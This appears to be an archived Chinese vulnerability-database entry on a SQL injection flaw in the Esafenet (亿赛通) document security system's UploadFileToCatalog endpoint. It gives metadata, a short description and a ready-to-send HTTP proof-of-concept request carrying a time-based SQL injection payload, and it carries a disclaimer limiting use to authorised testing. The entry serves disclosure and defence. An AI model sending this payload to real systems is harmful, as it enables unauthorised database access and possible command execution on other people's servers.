---
title: 亿赛通电子文档安全系统 UploadFileToCatalog SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全系统UploadFileToCatalog
published: '2024-02-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/a2527f40-995f-4912-a115-484e72ed8c45
biupoc_url: https://poc.biu.life/ti/sGdPszOZ68-5UkQFBm5Hk-iy7SauoflEpyd1kwX3gLElbFZ5gcvj_HqV7zEvbfOO_0gdyLIYSWviMscSfqWURM6OJEDNV_Kv3LLERADV6Js_5NsXqbF9N9-8OuWxKFad
references: []
---

# 亿赛通电子文档安全系统 UploadFileToCatalog SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sGdPszOZ68-5UkQFBm5Hk-iy7SauoflEpyd1kwX3gLElbFZ5gcvj_HqV7zEvbfOO_0gdyLIYSWviMscSfqWURM6OJEDNV_Kv3LLERADV6Js_5NsXqbF9N9-8OuWxKFad) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全系统UploadFileToCatalog
- **收录日期**：2024-02-20
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全系统 UploadFileToCatalog 存在SQL注入漏洞，攻击者可以获取数据库信息，特别情况下可以执行系统命令。

## PoC

```http
POST /CDGServer3/js/../policy/UploadFileToCatalog?fromurl=../user/dataSearch.jsp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
 
id=1';WAITFOR DELAY '0:0:3'--
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全系统-uploadfiletocatalog-sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全系统-uploadfiletocatalog-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/a2527f40-995f-4912-a115-484e72ed8c45
- 无
